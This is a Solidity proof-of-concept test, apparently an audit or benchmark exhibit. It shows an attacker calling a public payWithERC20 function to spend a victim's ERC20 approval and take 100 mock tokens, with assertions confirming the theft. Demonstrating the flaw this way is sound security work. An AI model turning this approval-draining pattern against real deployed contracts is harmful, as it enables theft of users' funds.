// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9013_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77A);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Realistic protocol setup: payment token enabled with a normal agent-creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Anyone can call the public Payment.payWithERC20 and spend the victim's approval.
        bytes memory data = abi.encodeWithSignature(
            "payWithERC20(address,uint256,address,address)",
            address(mockToken),
            100e18,
            victim,
            attacker
        );
        bool ok = _bypass("publicPayWithERC20", address(blueprint), data);
        assertTrue(ok, "public payWithERC20 bypass failed");

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim balance did not decrease");
    }
}
